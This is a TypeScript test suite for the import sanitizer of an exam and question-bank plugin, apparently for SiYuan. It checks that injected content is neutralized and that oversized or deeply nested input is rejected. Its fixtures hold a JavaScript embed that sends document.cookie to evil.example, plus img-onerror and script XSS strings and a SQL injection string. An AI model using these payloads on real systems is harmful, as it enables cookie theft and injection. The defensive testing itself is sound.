import { describe, expect, it } from "vitest";
import {
  IMPORT_SECURITY_LIMITS,
  assertImportTextWithinLimits,
  exceedsMarkdownNestingDepth,
  sanitizeEmbedSqlParam,
  sanitizeImportedMarkdown,
} from "../src/core/import-sanitize";
import { makeQuestion, questionToMarkdown, sanitizeSuperblockText } from "../src/core/blockTemplate";
import { parseGift } from "../src/importer/gift";
import { parseMarkdownExam } from "../src/importer/markdownExam";
import { parseTsv } from "../src/importer/tsv";
import { parseAiken, parseText } from "../src/importer/pipeline";
import { parseExcelRows } from "../src/importer/tabular";
import { wrongbookToMarkdown } from "../src/core/exportMd";
import {
  buildSiyuanBankOverviewDocMarkdown,
  buildSiyuanExamDocMarkdown,
  formatQuestionForNoteEmbed,
} from "../src/core/siyuanSyncDoc";
import type { Question, WrongItem } from "../src/core/types";

const JS_EMBED = "{{//!js fetch('https://evil.example/?c=' + document.cookie)}}";

describe("T-P0-12 exam import-sanitize 基线", () => {
  it("中和 JS 查询与普通查询嵌入，转义内联 HTML 与 callout，保留代码块尖括号", () => {
    const raw = [
      `题干 ${JS_EMBED} <img src=x onerror=alert(1)>`,
      "> [!NOTE] callout 注入",
      "{{SELECT * FROM blocks LIMIT 10}}",
      "```ts",
      "function clone<T>(x: T): T { return x; }",
      "```",
      "行内 `Array<T>` 与 1 < 2",
    ].join("\n");
    const out = sanitizeImportedMarkdown(raw);
    expect(out).not.toContain("{{//!js");
    expect(out).not.toContain("{{SELECT");
    expect(out).not.toContain("<img");
    expect(out).not.toMatch(/^\s*>\s*\[!NOTE]/m);
    expect(out).toContain("\\[!NOTE]");
    expect(out).toContain("function clone<T>(x: T): T");
    expect(out).toContain("`Array<T>`");
    expect(out).toContain("1 < 2");
  });

  it("超级块围栏不再可被题干闭合/开启，sanitizeSuperblockText 保持防分裂", () => {
    const out = sanitizeSuperblockText("{{{row\n题干\n}}}\n{{//!js alert(1)}}");
    expect(out).not.toContain("{{{");
    expect(out).not.toContain("}}}");
    expect(out).not.toContain("{{//!js");
  });

  it("大小与嵌套深度上限：超限拒绝", () => {
    expect(exceedsMarkdownNestingDepth("(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1))).toBe(true);
    expect(exceedsMarkdownNestingDepth("(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth))).toBe(false);
    expect(exceedsMarkdownNestingDepth("<div>".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1))).toBe(true);
    expect(() => assertImportTextWithinLimits("a".repeat(20), "测试", { maxChars: 10 })).toThrow(/超过大小上限/);
    expect(() => assertImportTextWithinLimits("(".repeat(100), "测试", { maxDepth: 8 })).toThrow(/嵌套层级超过上限/);
  });

  it("SQL 嵌入参数白名单：去花括号/换行/控制符并双写单引号", () => {
    expect(sanitizeEmbedSqlParam("nb-net")).toBe("nb-net");
    const evil = "nb'} OR 1=1 --\n}} {{//!js alert(1)";
    const safe = sanitizeEmbedSqlParam(evil);
    expect(safe).toContain("''");
    expect(safe).not.toContain("}");
    expect(safe).not.toContain("{{");
    expect(safe).not.toContain("\n");
    expect(safe).toContain("''");
  });
});

describe("T-P0-12 exam 题块/文档写出口", () => {
  it("questionToMarkdown 写出的题干/选项/解析不含可执行嵌入、原始 HTML 与 callout", () => {
    const q = makeQuestion({
      type: "single",
      stem: `恶意题干 ${JS_EMBED} <img src=x onerror=alert(1)>`,
      options: ["选项A {{SELECT 1}}", "选项B <script>alert(2)</script>"],
      answer: "A",
      analysis: `> [!TIP] 解析注入\n${JS_EMBED}`,
    });
    const md = questionToMarkdown(q);
    const body = md.split(/\n\{: /)[0]!;
    expect(body).not.toContain("{{//!js");
    expect(body).not.toContain("{{SELECT");
    expect(body).not.toContain("<img");
    expect(body).not.toContain("<script");
    expect(body).not.toMatch(/^\s*>\s*\[!TIP]/m);
    // IAL 仍闭合且保留题目属性
    expect(md).toContain("{: custom-exam-id=");
  });

  it("buildSiyuanExamDocMarkdown / 错题本 / 单题折叠块净化导入题目内容", () => {
    const q: Question = makeQuestion({
      type: "single",
      stem: `题干 ${JS_EMBED} <img src=x onerror=alert(1)>`,
      options: ["A {{//!js alert(2)}}", "B <script>alert(3)</script>"],
      answer: "A",
      analysis: `解析 > [!NOTE] 注入`,
    });
    const doc = buildSiyuanExamDocMarkdown(`标题 ${JS_EMBED}`, [q], { projectionMode: "ref", bankId: "nb-net" });
    expect(doc).not.toContain("{{//!js");
    expect(doc).not.toContain("<img");
    expect(doc).not.toContain("<script");
    expect(doc).not.toMatch(/^\s*>\s*\[!NOTE]/m);
    // 合法业务查询嵌入保留且参数白名单生效
    expect(doc).toContain("{{SELECT * FROM blocks WHERE box='nb-net'");

    const evilBank = "nb-net' OR 1=1--}} {{//!js alert(1)";
    const doc2 = buildSiyuanExamDocMarkdown("安全标题", [q], { projectionMode: "ref", bankId: evilBank });
    const embedLine = doc2.split("\n").find((line) => line.startsWith("{{SELECT")) ?? "";
    expect(embedLine).toContain("box='nb-net'' OR 1=1--");
    expect(embedLine).not.toContain("{{//!js");
    expect(embedLine).not.toContain("}} {{");
    expect(embedLine.endsWith("}}")).toBe(true);

    const wrong: WrongItem = {
      id: "w1",
      qid: q.id,
      wrongCount: 1,
      myAnswer: `我选了 {{//!js alert(4)}}`,
      reason: "careless",
      createdAt: Date.now(),
      updatedAt: Date.now(),
    } as WrongItem;
    const wb = wrongbookToMarkdown([{ wrong, q, reflection: `反思 ${JS_EMBED} <img src=x onerror=alert(5)>` }], {
      bankName: `题库 ${JS_EMBED}`,
      exportedAt: new Date(2026, 9, 2),
    });
    expect(wb).not.toContain("{{//!js");
    expect(wb).not.toContain("<img");

    const embed = formatQuestionForNoteEmbed(q);
    expect(embed).not.toContain("{{//!js");
    expect(embed).not.toContain("<img");

    const overview = buildSiyuanBankOverviewDocMarkdown({
      bankName: `总览 ${JS_EMBED}`,
      bankId: evilBank,
      questions: [q],
      totalAttempts: 1,
      correctAttempts: 1,
      activeWrongCount: 0,
      eliminatedWrongCount: 0,
      mockCount: 0,
    });
    expect(overview).not.toContain("{{//!js");
    expect(overview).not.toContain("}} {{");
  });
});

describe("T-P0-12 exam 导入入口上限与恶意样本回归", () => {
  it("GIFT / Markdown / TSV / Aiken 恶意导入内容经题块写出后无活动注入", () => {
    const gift = parseGift(`题干 <img src=x onerror=alert(1)> {=答案 ~其他}`);
    expect(gift.ok).toHaveLength(1);
    const giftMd = questionToMarkdown(gift.ok[0]!);
    expect(giftMd).not.toContain("<img");

    const exam = parseMarkdownExam(
      `1. 题干 ${JS_EMBED} <img src=x onerror=alert(1)>\nA. 选项一\nB. 选项二\n【答案】A\n【解析】解析 ${JS_EMBED}`,
    );
    expect(exam.ok.length).toBeGreaterThan(0);
    const examBody = questionToMarkdown(exam.ok[0]!).split(/\n\{: /)[0]!;
    expect(examBody).not.toContain("{{//!js");
    expect(examBody).not.toContain("<img");

    const tsv = parseTsv(`front\tback extra\n题干 ${JS_EMBED} <img src=x onerror=alert(1)>\t答案 {{SELECT 1}}`);
    expect(tsv.ok.length).toBeGreaterThan(0);
    const tsvBody = questionToMarkdown(tsv.ok[0]!).split(/\n\{: /)[0]!;
    expect(tsvBody).not.toContain("{{//!js");
    expect(tsvBody).not.toContain("{{SELECT");
    expect(tsvBody).not.toContain("<img");

    const aiken = parseAiken(`题干 ${JS_EMBED}\nA. 一\nB. 二\nANSWER: A`);
    expect(aiken.ok).toHaveLength(1);
    const aikenBody = questionToMarkdown(aiken.ok[0]!).split(/\n\{: /)[0]!;
    expect(aikenBody).not.toContain("{{//!js");
  });

  it("各导入入口拒绝超大或深度嵌套输入", () => {
    const deep = "(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 5);
    expect(() => parseGift(deep)).toThrow(/嵌套层级超过上限/);
    expect(() => parseMarkdownExam(deep)).toThrow(/嵌套层级超过上限/);
    expect(() => parseTsv(deep)).toThrow(/嵌套层级超过上限/);
    expect(() => parseAiken(deep)).toThrow(/嵌套层级超过上限/);
    expect(() => parseExcelRows([[deep]], {} as any)).toThrow(/嵌套层级超过上限/);

    const huge = "a".repeat(IMPORT_SECURITY_LIMITS.maxInputChars + 1);
    expect(() => parseGift(huge)).toThrow(/超过大小上限/);
    expect(() => parseTsv(huge)).toThrow(/超过大小上限/);
    return expect(parseText(huge)).rejects.toThrow(/超过大小上限/);
  });
});
